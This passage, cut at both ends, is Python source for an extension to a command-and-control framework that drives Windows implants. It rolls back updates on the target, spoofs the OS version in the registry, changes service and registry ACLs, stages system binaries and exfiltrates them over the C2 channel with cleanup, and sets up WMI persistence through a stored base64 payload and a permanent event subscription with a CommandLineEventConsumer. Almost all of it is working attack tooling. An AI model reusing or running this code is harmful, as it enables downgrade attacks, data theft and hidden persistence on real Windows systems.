    dry = bool(cfg["dry"])
    confirmed = bool(cfg.get("confirm")) or bool(_ctx_get("confirm"))
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate rollback stages boot-time restore. Pass --confirm (or --dry-run).")
        return False
    try:
        rtime = int(cfg.get("rtime") or 5)
    except ValueError:
        rtime = 5
    pairs = [["auto", f] for f in files]
    flags = (F_DRYRUN if dry else 0) | (F_REBOOT if (cfg["reboot"] and not dry) else 0) | (F_NO_TI_START if cfg["noti"] else 0)
    return _run_bof(demon, "downdate rollback", CMD_ROLLBACK, flags, rtime, cfg.get("bdir") or "", "", pairs, wait=60)


def _local_sha256(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(65536), b""):
            h.update(chunk)
    return h.hexdigest()


def _verify_downloaded_loot(basename, want_sha, timeout_s=12):
    """Find downloaded file in teamserver loot dir and verify SHA-256 against BOF in-stream hash."""
    loot_dir = os.path.expanduser("~/github/maelstrom/data/loot/files")
    if not os.path.isdir(loot_dir):
        return None, "loot dir not found locally (non-local MOP?)"
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        cands = []
        try:
            for fn in os.listdir(loot_dir):
                if fn == basename or fn.startswith(basename + "__"):
                    p = os.path.join(loot_dir, fn)
                    if os.path.isfile(p):
                        cands.append(p)
            cands.sort(key=lambda x: os.path.getmtime(x), reverse=True)
        except OSError:
            pass
        for p in cands:
            try:
                sz = os.path.getsize(p)
                if sz == 0:
                    continue
                if _local_sha256(p) == want_sha.lower():
                    return p, "sha256-verified"
            except OSError:
                pass
        time.sleep(0.7)
    return None, "download not completed/verified in time"


# ---------------------------------------------------------------------------
# Reverse-engineering library helpers (pure Python on the operator side).
# They only run on Kali (never on the target) and never modify system loot files —
# they copy verified loot into an optional clean `--lib` directory and maintain a
# `MANIFEST.sha256` (verifiable with `sha256sum -c`) plus a `.hash_index.json` cache
# that maps SHA-256 -> library filenames for fast `--skip-existing` lookups.
# ---------------------------------------------------------------------------

def _lib_index_path(lib_dir):
    return os.path.join(lib_dir, ".hash_index.json")


def _lib_read_index(lib_dir):
    p = _lib_index_path(lib_dir)
    try:
        if os.path.isfile(p):
            d = json.loads(open(p, encoding="utf-8").read() or "{}")
            if isinstance(d, dict):
                return d
    except Exception:
        pass
    return {}


def _lib_write_manifest(lib_dir, index):
    """Rebuild MANIFEST.sha256 from index entries that still exist and hash-match."""
    lines = []
    for sha in sorted(index.keys()):
        rels = index.get(sha) or []
        for rel in sorted(set(rels)):
            fp = os.path.join(lib_dir, rel)
            if os.path.isfile(fp) and _local_sha256(fp) == sha.lower():
                lines.append("%s  %s" % (sha.lower(), rel.replace(os.sep, "/")))
    tmp = os.path.join(lib_dir, "MANIFEST.sha256.tmp")
    with open(tmp, "w", encoding="utf-8") as fh:
        fh.write("\n".join(lines) + ("\n" if lines else ""))
    os.replace(tmp, os.path.join(lib_dir, "MANIFEST.sha256"))


def _lib_lookup_hash(lib_dir, want_sha):
    """Find an existing library file with exact verified SHA-256 (checks real file hash)."""
    if not lib_dir or not want_sha:
        return None
    want = want_sha.lower()
    idx = _lib_read_index(lib_dir)
    # Fast path: index lists known relative filenames for this hash.
    candidates = list(idx.get(want) or [])
    # Fallback: scan flat lib files if index was not written yet.
    if not candidates and os.path.isdir(lib_dir):
        try:
            candidates = [fn for fn in os.listdir(lib_dir)
                          if os.path.isfile(os.path.join(lib_dir, fn)) and not fn.startswith(".") and fn != "MANIFEST.sha256"]
        except OSError:
            candidates = []
    for rel in candidates:
        fp = os.path.join(lib_dir, rel)
        try:
            if os.path.isfile(fp) and _local_sha256(fp) == want:
                return rel
        except OSError:
            continue
    return None


def _lib_store_file(lib_dir, src_loot_path, sha256, base_name):
    """Copy verified loot into lib dir with collision-safe naming and update MANIFEST.sha256 + index."""
    if not lib_dir or not src_loot_path or not os.path.isfile(src_loot_path):
        return ""
    os.makedirs(lib_dir, exist_ok=True)
    sha = sha256.lower()
    # Sanitize basename to a single safe filename component.
    safe = os.path.basename(base_name.replace("/", "\\")) or ("file_" + sha[:12])
    rel = safe
    dst = os.path.join(lib_dir, rel)
    if os.path.isfile(dst):
        existing_sha = _local_sha256(dst)
        if existing_sha != sha:
            stem, ext = os.path.splitext(safe)
            rel = "%s_%s%s" % (stem, sha[:10], ext)
            dst = os.path.join(lib_dir, rel)
    if not os.path.isfile(dst) or _local_sha256(dst) != sha:
        shutil.copy2(src_loot_path, dst)
    # Double-check copy integrity before registering in manifest.
    if _local_sha256(dst) != sha:
        return ""
    idx = _lib_read_index(lib_dir)
    lst = list(idx.get(sha) or [])
    if rel not in lst:
        lst.append(rel)
        idx[sha] = lst
    tmp_idx = _lib_index_path(lib_dir) + ".tmp"
    with open(tmp_idx, "w", encoding="utf-8") as fh:
        json.dump(idx, fh, indent=2)
    os.replace(tmp_idx, _lib_index_path(lib_dir))
    _lib_write_manifest(lib_dir, idx)
    return dst


def _clean_staging_batch(demon, batch_outdir, staged_outpaths, threaded):
    """Run BOF F_COL_CLEANSTAGE to delete staged copies of downloaded files from one batch dir.

    Safe by construction: the BOF refuses any path under C:\\Windows and only deletes
    the basenames we pass inside batch_outdir (plus its own manifest.tsv).
    """
    if not staged_outpaths:
        return False
    pairs = [["auto", p] for p in staged_outpaths[:64]]
    res = _run_bof(demon, "downdate collect --clean-staging", CMD_COLLECT, F_COL_CLEANSTAGE,
                   5, "", batch_outdir, pairs, wait=60, threaded=threaded)
    txt = _extract_output_text(res) if res else ""
    return "Cleaned staging" in txt or "Cleaned staging" in txt.replace("\r", "")


# Regex patterns anchored on tab-delimited numeric/version and 64-hex SHA-256 fields so records
# still parse cleanly even if CoffeeLdr output chunks split or concatenate line boundaries.
_COLLECTED_RE = re.compile(r"COLLECTED\t([^\t\r\n]+)\t([^\t\r\n]+)\t(\d+)\t([^\t\r\n]+)\t([0-9a-fA-F]{64})")
_CANDIDATE_RE = re.compile(r"CANDIDATE\t([^\t\r\n]+)\t(\d+)\t([^\t\r\n]+)")


def _concat_bof_outputs(res):
    """Concatenate raw `Output` text from MOP task outputs in order (without JSON noise)."""
    parts = []
    def walk(o):
        if isinstance(o, dict):
            if isinstance(o.get("Output"), str) and o.get("Output"):
                parts.append(o["Output"])
            for v in o.values():
                if isinstance(v, (dict, list)):
                    walk(v)
        elif isinstance(o, list):
            for it in o:
                walk(it)
    walk(res)
    return "".join(parts)


def dd_collect(demonID, *param):
    """Advanced binary collector for reverse engineering, diffing and BYOVD research.

    Supports presets (including `top100` = 100 curated files, category presets, `byovd`),
    bare filenames, full paths, all WinSxS versions, EDR `.sys` `--find`, plan-only `--list`,
    chunked downloads with isolated per-batch staging cleanup, operator `--lib` library with
    MANIFEST.sha256 and `--skip-existing` hash dedup, plus client-side filters.
    """
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False

    items = [str(a) for a in param]
    # Manual scan for multi-value flags (--preset, --file, --find, --include, --exclude).
    presets_req, files, find_pats, includes, excludes = [], [], [], [], []
    sb = {
        "--no-download": "nodl", "--all": "all", "--confirm": "confirm",
        "--list": "list", "--dry-run": "list", "--clean-staging": "clean",
        "--keep-staging": "keepstage", "--skip-existing": "skipexist",
        "--threaded": "thr", "--non-threaded": "nothr",
    }
    sv = {
        "--outdir": "outdir", "--batch-size": "bsize", "--max-size": "maxmb",
        "--lib": "lib", "--only-ext": "onlyext", "--dl-timeout": "dltimeout", "--bof-wait": "bofwait",
    }
    rest = []
    i = 0
    while i < len(items):
        tok = items[i]
        if tok == "--preset":
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_INFO, "downdate: --preset requires a name")
                return False
            presets_req.append(items[i + 1]); i += 2; continue
        if tok == "--file":
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_INFO, "downdate: --file requires a path or filename")
                return False
            files.append(items[i + 1]); i += 2; continue
        if tok == "--find":
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_INFO, "downdate: --find requires a pattern")
                return False
            find_pats.append(items[i + 1]); i += 2; continue
        if tok in ("--include", "--exclude"):
            if i + 1 >= len(items):
                demon.ConsoleWrite(demon.CONSOLE_INFO, "%s requires a substring" % tok)
                return False
            if tok == "--include":
                includes.append(items[i + 1].lower())
            else:
                excludes.append(items[i + 1].lower())
            i += 2; continue
        rest.append(tok)
        i += 1

    cfg = _parse_kv(demon, rest, sb, sv)
    if cfg is None:
        return False

    all_flag = bool(cfg.get("all"))
    list_flag = bool(cfg.get("list"))
    nodl = bool(cfg.get("nodl"))
    # Staging cleanup runs AFTER verified downloads (never when leaving files on target or skipping download).
    clean_staging = not nodl and not list_flag and not cfg.get("keepstage")
    # Default NON-THREADED for collector: CoffeeLdr uses shared global output state, so sequential
    # non-threaded BOF tasks are the safest model. `--threaded` is an explicit opt-in (and even then
    # _wait_task_done serializes batches so two BOFs never run concurrently on the target).
    threaded = bool(cfg.get("thr")) and not cfg.get("nothr")

    try:
        batch_size = int(cfg.get("bsize") or 32)
    except ValueError:
        demon.ConsoleWrite(demon.CONSOLE_INFO, "--batch-size must be an integer 1..64 (BOF per-run buffer cap is 64)")
        return False
    if batch_size < 1 or batch_size > 64:
        demon.ConsoleWrite(demon.CONSOLE_INFO, "--batch-size must be 1..64 (single BOF run holds up to 64 resolved files)")
        return False

    max_mb = None
    if cfg.get("maxmb") is not None:
        try:
            max_mb = float(cfg.get("maxmb"))
            if max_mb <= 0:
                raise ValueError
        except ValueError:
            demon.ConsoleWrite(demon.CONSOLE_INFO, "--max-size must be a positive number of MB")
            return False

    try:
        dl_timeout = int(cfg.get("dltimeout") or 240)
        bof_wait = int(cfg.get("bofwait") or (180 if (all_flag or find_pats) else 120))
    except ValueError:
        demon.ConsoleWrite(demon.CONSOLE_INFO, "--dl-timeout and --bof-wait must be integers")
        return False

    only_exts = None
    if cfg.get("onlyext"):
        only_exts = set()
        for part in str(cfg.get("onlyext")).split(","):
            part = part.strip().lower()
            if part:
                if not part.startswith("."):
                    part = "." + part
                only_exts.add(part)

    lib_dir = os.path.expanduser(cfg.get("lib") or "").strip() if cfg.get("lib") else ""
    if cfg.get("skipexist") and not lib_dir:
        # Sensible default library when operator asks for dedup without naming a dir.
        lib_dir = os.path.expanduser("~/downdate-library")
        demon.ConsoleWrite(demon.CONSOLE_INFO, "downdate: --skip-existing without --lib -> using default library %s" % lib_dir)
    if lib_dir:
        try:
            os.makedirs(lib_dir, exist_ok=True)
        except OSError as e:
            demon.ConsoleWrite(demon.CONSOLE_INFO, "downdate: cannot create --lib dir %s (%s)" % (lib_dir, e))
            return False

    # Validate requested presets and build explicit spec list (deduplicated case-insensitively).
    explicit_specs = []
    for pname in presets_req:
        if pname not in COLLECT_PRESETS:
            demon.ConsoleWrite(demon.CONSOLE_INFO, "Unknown collect preset '%s' — run `downdate presets` for valid names." % pname)
            return False
        for dst in COLLECT_PRESETS[pname]:
            explicit_specs.append(dst)
    for f in files:
        explicit_specs.append(f)

    seen_spec = set()
    dedup_specs = []
    for s in explicit_specs:
        key = s.strip().lower()
        if key and key not in seen_spec:
            seen_spec.add(key)
            dedup_specs.append(s.strip())

    if not dedup_specs and not find_pats:
        demon.ConsoleWrite(demon.CONSOLE_INFO, "Specify at least one --preset NAME, --file SPEC or --find PATTERN (e.g. --preset top100).")
        return False

    base_outdir = cfg.get("outdir") or "C:\\Users\\Public\\downdate-collect"
    base_outdir = base_outdir.rstrip("\\")

    # Build job queue. Find jobs run one BOF scan per pattern (C resolves up to 64 hits per pattern);
    # explicit specs are chunked into batches of `batch_size` so staging on target stays small.
    jobs = []
    # Find jobs run standalone per pattern (never mix explicit specs into a find scan so neither
    # side hits the BOF's 64-resolved-files per-run cap); explicit specs run in their own batches after.
    if find_pats:
        fl = (F_COL_FIND | (F_COL_ALL if all_flag else 0) | (F_COL_LIST if list_flag else 0))
        for pat in find_pats:
            jobs.append((fl, pat, []))
    if dedup_specs:
        fl = (F_COL_ALL if all_flag else 0) | (F_COL_LIST if list_flag else 0)
        for off in range(0, len(dedup_specs), batch_size):
            chunk = dedup_specs[off:off + batch_size]
            jobs.append((fl, "", [["auto", s] for s in chunk]))

    batch_outdirs_used = []
    all_records = []        # downloaded / verified / already-in-lib / failed records
    all_skipped = []        # filtered out by --include/--exclude/--max-size/--only-ext
    all_candidates = []     # list mode rows
    all_manual = []         # staging paths left on target when --no-download or download failed
    jobs_run = 0

    for ji, (jflags, sbuild, bpairs) in enumerate(jobs):
        # Isolate staging per batch when cleaning so cleanup of batch N never touches batch N+1.
        bdir = (base_outdir + "\\b%02d" % (ji + 1)) if (clean_staging and not list_flag) else base_outdir
        jobs_run += 1
        label = "downdate collect" + (" --find " + sbuild if sbuild else "") + (" --all" if all_flag else "") + (" batch %d/%d" % (ji + 1, len(jobs)))
        res = _run_bof(demon, label, CMD_COLLECT, jflags, 5, "", bdir, bpairs,
                       sbuild=sbuild, wait=bof_wait, threaded=threaded)
        out_text = _extract_output_text(res) if res else ""

        # Safety gate: if a BOF batch did not reach state 'done' (or its outputs are missing),
        # do NOT queue further batches onto a potentially busy implant. Report and stop cleanly.
        if isinstance(res, dict) and str(res.get("state", "done")) in _TASK_NONTERMINAL:
            summary_lines = ["[-] Batch %d/%d did not reach state 'done' (state=%s) — aborted remaining batches to protect session (no overlapping BOFs)." % (
                ji + 1, len(jobs), res.get("state"))]
            demon.ConsoleWrite(demon.CONSOLE_INFO, "\n".join(summary_lines))
            return {"ok": False, "mode": ("list" if list_flag else "download"), "error": "batch timeout / non-terminal state",
                    "batches_completed": ji, "records_so_far": all_records}
        if not out_text and not isinstance(res, dict):
            summary_lines = ["[-] Batch %d/%d returned no BOF output object — aborted remaining batches for safety." % (ji + 1, len(jobs))]
            demon.ConsoleWrite(demon.CONSOLE_INFO, "\n".join(summary_lines))
            return {"ok": False, "mode": ("list" if list_flag else "download"), "error": "empty BOF response",
                    "batches_completed": ji, "records_so_far": all_records}

        if list_flag:
            cand_txt = _concat_bof_outputs(res) or out_text
            for m in _CANDIDATE_RE.finditer(cand_txt):
                all_candidates.append({"path": m.group(1), "bytes": int(m.group(2)), "version": m.group(3)})
            continue

        # Collect per-batch COLLECTED records; track ALL staged paths for cleanup (even filtered ones).
        batch_collected = []
        batch_staged_paths = []
        col_txt = _concat_bof_outputs(res) or out_text
        for m in _COLLECTED_RE.finditer(col_txt):
            rec = {"staging": m.group(1), "source": m.group(2), "bytes": int(m.group(3)),
                   "version": m.group(4).strip(), "sha256": m.group(5).lower()}
            batch_collected.append(rec)
            batch_staged_paths.append(rec["staging"])

        # Client-side filters decide what is worth pulling over C2; rest is dropped (and cleaned on target).
        batch_kept = []
        for r in batch_collected:
            sname = r["source"]
            low_src = sname.lower()
            ext = os.path.splitext(sname)[1].lower()
            why = None
            if only_exts and ext not in only_exts:
                why = "ext filter"
            elif includes and not any(inc in low_src for inc in includes):
                why = "include filter"
            elif excludes and any(exc in low_src for exc in excludes):
                why = "exclude filter"
            elif max_mb is not None and r["bytes"] > max_mb * 1048576:
                why = "max-size filter (%.1f MB)" % (r["bytes"] / 1048576.0)
            if why:
                r2 = dict(r); r2["status"] = "skipped: " + why
                all_skipped.append(r2)
            else:
                batch_kept.append(r)

        if nodl:
            for r in batch_kept:
                r["status"] = "staged-on-target"
                all_records.append(r)
            all_manual.extend(r["staging"] for r in batch_kept)
            continue

        # Exfiltrate batch records over native MOP download with SHA-256 verification.
        # Files that FAIL verification are NEVER deleted from staging on target — they are left
        # in batch_outdir so the operator can re-run `download <staging>` once C2 finishes assembling them.
        failed_staging_set = set()
        for r in batch_kept:
            outpath = r["staging"]
            base = outpath.replace("/", "\\").split("\\")[-1]
            want_sha = r["sha256"]
            size_mb = r["bytes"] / 1048576.0 if r["bytes"] else 0.0

            # Dedup shortcut: if --skip-existing and lib already holds verified bytes of this hash, skip download.
            if cfg.get("skipexist") and lib_dir:
                hit = _lib_lookup_hash(lib_dir, want_sha)
                if hit:
                    full_hit = os.path.join(lib_dir, hit)
                    r["loot_path"] = ""
                    r["lib_path"] = full_hit
                    r["status"] = "already-in-lib (sha256 match, skipped download)"
                    all_records.append(r)
                    continue

            ok, _data = _mop_http_task(demon.DemonID, "download", {"path": outpath}, "download " + outpath, wait=dl_timeout)
            # Adaptive verify window: C2 chunk assembly on TS can finish AFTER task ack.
            verify_t = min(300.0, max(30.0, size_mb * 20.0 + 30.0))
            local_p, status = _verify_downloaded_loot(base, want_sha, timeout_s=verify_t) if want_sha else (None, "no-sha")
            if not local_p and want_sha:
                # One extra grace pass if HTTP timed out or file was still assembling on TS.
                local_p, status = _verify_downloaded_loot(base, want_sha, timeout_s=30.0)
            r["loot_path"] = local_p or ""
            r["lib_path"] = ""
            r["status"] = status
            if local_p and str(status).startswith("sha256-verified"):
                # Verified on Kali: optional copy into operator --lib library with MANIFEST.sha256.
                if lib_dir:
                    lp = _lib_store_file(lib_dir, local_p, want_sha, base)
                    r["lib_path"] = lp or ""
            if not local_p:
                r["status"] = ("download task failed HTTP; " if not ok else "") + status
                failed_staging_set.add(outpath)
            all_records.append(r)

        # Remove from target ONLY staged files that are verified/cached OR intentionally filtered out.
        # Never remove staged files of failed downloads — operator can still fetch them from target.
        to_clean_paths = [p for p in batch_staged_paths if p not in failed_staging_set]
        if clean_staging and to_clean_paths:
            cleaned_ok = _clean_staging_batch(demon, bdir, to_clean_paths, threaded)
            batch_outdirs_used.append((bdir, cleaned_ok))

    # Build concise operator summary + persistent reverse index in teamserver loot.
    summary_lines = []
    if list_flag:
        summary_lines.append("[+] downdate collect LIST/plan: %d candidate file(s) resolved across %d BOF run(s). Nothing written to disk." % (len(all_candidates), jobs_run))
        tot_bytes = sum(c["bytes"] for c in all_candidates)
        summary_lines.append("    Total size on target: %.2f MB (%d bytes). Filter flags apply on download (use without --list to pull)." % (tot_bytes / 1048576.0, tot_bytes))
        show = all_candidates
        for c in show[:150]:
            summary_lines.append("  %-62s %9.1f KB  %s" % (c["path"].split("\\")[-1] + " (" + c["path"] + ")", c["bytes"] / 1024.0, c["version"]))
        if len(all_candidates) > 150:
            summary_lines.append("  ... (+%d more candidate(s) omitted from summary)" % (len(all_candidates) - 150))
        summary_dict = {"ok": True, "mode": "list", "candidates_count": len(all_candidates), "candidates": all_candidates}
        demon.ConsoleWrite(demon.CONSOLE_INFO, "\n".join(summary_lines))
        # Expose structured summary as CTX["last"] so `mop.py task` returns it directly in JSON
        # (MOP's run_script returns CTX["last"], not Python's return value).
        CTX["last"] = summary_dict
        return summary_dict

    ver_cnt = sum(1 for r in all_records if str(r.get("status", "")).startswith("sha256-verified") or str(r.get("status", "")).startswith("already-in-lib"))
    skip_cnt = len(all_skipped)
    fail_cnt = sum(1 for r in all_records if not (str(r.get("status", "")).startswith("sha256-verified") or str(r.get("status", "")).startswith("already-in-lib") or str(r.get("status", "")).startswith("staged-on-target")))
    clean_cnt = sum(1 for _, okc in batch_outdirs_used if okc)

    summary_lines.append("[+] downdate collect summary: %d BOF batch(es), %d staged file(s) seen, %d ready/verified, %d skipped by filter, %d failed/download-pending."
                         % (jobs_run, len(all_records) + skip_cnt, ver_cnt, skip_cnt, fail_cnt))
    if clean_staging:
        summary_lines.append("    Target staging cleanup: %d/%d batch dir(s) cleaned after download." % (clean_cnt, len(batch_outdirs_used)))
    if lib_dir:
        summary_lines.append("    Local library: %s (MANIFEST.sha256 updated — verify with: sha256sum -c MANIFEST.sha256)" % lib_dir)
    if all_skipped:
        summary_lines.append("    Filtered out (not downloaded): %s" % ", ".join(sorted(set(r["source"].split("\\")[-1] for r in all_skipped))[:20])
                             + (" ..." if len(set(r["source"] for r in all_skipped)) > 20 else ""))
    for r in all_records[:160]:
        tag = "OK" if (str(r["status"]).startswith("sha256-verified") or str(r["status"]).startswith("already-in-lib")) else r["status"]
        dest = r.get("lib_path") or r.get("loot_path") or r["staging"]
        summary_lines.append("  [%s] %-24s ver=%-22s %8.1f KB sha256=%s -> %s" % (
            tag if len(tag) <= 14 else tag[:14], r["source"].split("\\")[-1], r.get("version", ""), r["bytes"] / 1024.0, r["sha256"][:12], dest))
    if len(all_records) > 160:
        summary_lines.append("  ... (+%d more records in downdate_reverse_index.json)" % (len(all_records) - 160))
    demon.ConsoleWrite(demon.CONSOLE_INFO, "\n".join(summary_lines))

    # Append machine-readable records to loot reverse index for offline diffing & provenance.
    try:
        idx_p = os.path.expanduser("~/github/maelstrom/data/loot/files/downdate_reverse_index.json")
        idx = []
        if os.path.isfile(idx_p):
            try:
                idx = json.loads(open(idx_p, encoding="utf-8").read() or "[]")
            except Exception:
                idx = []
        if not isinstance(idx, list):
            idx = []
        for r in all_records:
            r["host"] = str(getattr(demon, "Computer", "") or "")
        idx.extend(all_records)
        with open(idx_p, "w", encoding="utf-8") as fh:
            json.dump(idx, fh, indent=2)
    except Exception:
        pass

    if all_manual:
        demon.ConsoleWrite(demon.CONSOLE_INFO, "Failed/staged files intentionally KEPT on target (retry with native `download <path>` once assembled):\n" +
                           "\n".join("  " + m for m in all_manual[:25]))

    summary_dict = {"ok": fail_cnt == 0 or ver_cnt > 0, "mode": "download", "batches": jobs_run,
                    "verified_or_cached": ver_cnt, "skipped_filter": skip_cnt, "failed": fail_cnt,
                    "records": all_records, "skipped": all_skipped}
    CTX["last"] = summary_dict
    return summary_dict


def dd_spoof(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    sb = {"--restore": "restore", "--dry-run": "dry", "--confirm": "confirm"}
    sv = {"--build": "build", "--ubr": "ubr"}
    cfg = _parse_kv(demon, param, sb, sv)
    if cfg is None:
        return False
    dry = bool(cfg["dry"])
    confirmed = bool(cfg.get("confirm")) or bool(_ctx_get("confirm"))
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate spoof writes HKLM CurrentVersion — pass --confirm.")
        return False
    flags = (F_RESTORE_VER if cfg["restore"] else 0) | (F_DRYRUN if dry else 0)
    ubr = 0
    if cfg.get("ubr") is not None:
        try:
            ubr = int(str(cfg["ubr"]), 10)
        except ValueError:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "--ubr must be an integer")
            return False
    return _run_bof(demon, "downdate spoof", CMD_SPOOF, flags, 5, "", "", [],
                    sbuild=cfg.get("build") or "", ubr=ubr, wait=45)


def dd_lockdown(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    soft = any(a.lower() == "--soft" for a in items)
    dry = any(a.lower() == "--dry-run" for a in items)
    stop_svc = any(a.lower() == "--stop-services" for a in items)
    confirmed = bool(_ctx_get("confirm")) or any(a.lower() == "--confirm" for a in items)
    for a in items:
        if a.lower() not in ("--soft", "--dry-run", "--confirm", "--stop-services"):
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "unknown flag %s for lockdown (allowed: --soft --stop-services --dry-run --confirm)" % a)
            return False
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate lockdown changes services and registry ACLs. Pass --confirm (or --dry-run).")
        return False
    flags = (F_DRYRUN if dry else 0) | (F_LK_SOFT if soft else 0) | (F_LK_STOP if stop_svc else 0)
    label = "downdate lockdown" + (" SOFT" if soft else "") + (" --stop-services" if stop_svc else "") + (" DRY-RUN" if dry else "")
    return _run_bof(demon, label, CMD_LOCKDOWN, flags, 5, "", "", [], wait=90)


def dd_unlock(demonID, *param):
    demon = Demon(demonID)
    if not _is_x64(demon):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate is x64 only")
        return False
    items = [str(a) for a in param]
    dry = any(a.lower() == "--dry-run" for a in items)
    light = any(a.lower() == "--light" for a in items)
    clear_p = any(a.lower() == "--clear-pending" for a in items)
    confirmed = bool(_ctx_get("confirm")) or any(a.lower() == "--confirm" for a in items)
    for a in items:
        if a.lower() not in ("--dry-run", "--confirm", "--light", "--clear-pending"):
            demon.ConsoleWrite(demon.CONSOLE_ERROR,
                               "unknown flag %s for unlock (allowed: --light --clear-pending --dry-run --confirm)" % a)
            return False
    if not dry and not confirmed:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate unlock modifies services, ACLs and policies. Pass --confirm (or --dry-run).")
        return False
    flags = (F_DRYRUN if dry else 0) | (F_LK_SOFT if light else 0) | (F_CLEAR_PENDING if clear_p else 0)
    label = "downdate unlock" + (" LIGHT" if light else " STRONG") + (" --clear-pending" if clear_p else "") + (" DRY-RUN" if dry else "")
    return _run_bof(demon, label, CMD_UNLOCK, flags, 5, "", "", [], wait=120)


# ---------------------------------------------------------------------------
# `downdate persist --method mof` — WMI CIM repository storage + permanent WMI event subscription
#
# Uses our mofstore BOF (mofstore.x64.o) via InlineExecute for every management step:
#   cmd 1 (STORE)             -> embeds base64 payload into a custom CIM class instance
#   cmd 3 (LIST) / cmd 2 (READ) -> status of stored payload (size + SHA-256 read from CIM)
#   cmd 4 (CLEAN)             -> deletes stored CIM instance (or whole custom class with --clean-cls)
#   cmd 5 (MOFCOMPILE_B64)    -> compiles an inline-generated .mof (subscription filter + consumer +
#                                binding) into root\subscription via mofcomp and deletes temp .mof
#   cmd 6 (DELETE_WQL_B64)    -> pure C COM IWbemServices::DeleteInstance by WQL (removes binding,
#                                filter and consumer from root\subscription — never drops classes)
#   cmd 7 (SUB_STATUS)        -> pure C COM check of __EventFilter & CommandLineEventConsumer presence
# ---------------------------------------------------------------------------

MS_CMD_STORE = 1
MS_CMD_READ = 2
MS_CMD_LIST = 3
MS_CMD_CLEAN = 4
MS_CMD_MOFCOMPILE_B64 = 5
MS_CMD_DELETE_WQL_B64 = 6
MS_CMD_SUB_STATUS = 7


def _mofstore_bof_path():
    """Locate mofstore.x64.o relative to downdate or mofstore-bof repo layout."""
    here = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else _kit_dir()
    cands = [
        os.path.join(_kit_dir(), "ObjectFiles", "mofstore.x64.o"),
        os.path.join(here, "ObjectFiles", "mofstore.x64.o"),
        os.path.join(here, "dist", "mofstore.x64.o"),
        os.path.expanduser("~/github/mofstore-bof/dist/mofstore.x64.o"),
    ]
    for c in cands:
        if c and os.path.isfile(c):
            return os.path.abspath(c)
    return cands[0]


def _run_mofstore(demon, label, cmd_id, flags, ns, cls, key, data_b64="", sha="", size_bytes=0, wait=120):
    """Execute mofstore BOF non-threaded through Maelstrom InlineExecute and collect raw output.

    Argument order matches go() in mofstore.c exactly:
      int cmd, int flags, str ns, str cls, str key, str data_b64, str sha256, int size_bytes.
    """
    obj = _mofstore_bof_path()
    if not os.path.isfile(obj):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "downdate persist: missing mofstore BOF %s" % obj)
        return "", ""

    pk = _make_packer()
    pk.addint(cmd_id)
    pk.addint(flags)
    pk.addstr(ns)
    pk.addstr(cls)
    pk.addstr(key)
    pk.addstr(data_b64)
    pk.addstr(sha)
    pk.addint(int(size_bytes))
    buf = pk.getbuffer()

    CTX["script_line"] = label
    CTX["task_line"] = label
    CTX["error"] = ""
    prev_wait = _ctx_get("wait")
    try:
        CTX["wait"] = int(wait)
        TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK, label)
        demon.InlineExecute(TaskID, "go", obj, buf, False)
    finally:
        CTX["wait"] = prev_wait

    res = _ctx_get("last")
    if res is not None:
        res = _wait_task_done(res, max_extra_wait_s=max(60, int(wait)))
    out_text = _concat_bof_outputs(res) if res is not None else ""
    return out_text, (res or {}).get("state", "unknown") if isinstance(res, dict) else ""


def _mof_escape(s):
    """Escape a Python string for a double-quoted MOF string literal (\\ -> \\\\, " -> \\")."""
    return str(s).replace("\\", "\\\\").replace('"', '\\"')


def _mop_native_line(demonID, line, wait=30):
    """Send a native Maelstrom command line (e.g. `rm <path>`) through MOP HTTP tasks endpoint."""
    import http.client
    import json
    base = os.environ.get("MAELSTROM_MOP_URL") or "http://127.0.0.1:40157"
    if "://" not in base:
        base = "http://" + base
    u = urlparse(base)
    tok = _mop_token()
    headers = {"Content-Type": "application/json"}
    if tok:
        headers["Authorization"] = "Bearer " + tok
    body = json.dumps({"line": line, "confirm": True, "wait": int(wait)})
    try:
        if u.scheme == "https":
            conn = http.client.HTTPSConnection(u.hostname, u.port or 443, timeout=int(wait) + 20)
        else:
            conn = http.client.HTTPConnection(u.hostname, u.port or 40157, timeout=int(wait) + 20)
        conn.request("POST", "/v1/sessions/%s/tasks" % demonID, body=body, headers=headers)
        resp = conn.getresponse()
        raw = resp.read().decode("utf-8", "replace")
        conn.close()
        return 200 <= resp.status < 300, raw[:300]
    except Exception as e:
        return False, str(e)


def _mof_persist_build_subscription_mof(name, cmdline, interval, event_ns=r"root\cimv2"):
    """Build a valid MOF text defining __EventFilter + CommandLineEventConsumer + binding.

    Uses MOF instance aliases ($filter, $consumer) for the binding references — mofcomp resolves
    them into exact object references for us, avoiding manual path quoting mistakes. No AUTORECOVER
    pragma on purpose: subscription instances persist in OBJECTS.DATA anyway and we do not want
    deleted temp .mof paths stored in registry autorecover lists.
    """
    ns_str = _mof_escape(event_ns)
    query = "SELECT * FROM __InstanceModificationEvent WITHIN %d WHERE TargetInstance ISA 'Win32_LocalTime'" % int(interval)
    lines = [
        '#pragma namespace ("%s")' % _mof_escape(r"\\.\root\subscription"),
        "",
        "instance of __EventFilter as $filter",
        "{",
        '    Name = "%s";' % _mof_escape(name),
        '    EventNamespace = "%s";' % _mof_escape(ns_str.replace("\\\\", "\\")),
        '    QueryLanguage = "WQL";',
        '    Query = "%s";' % _mof_escape(query),
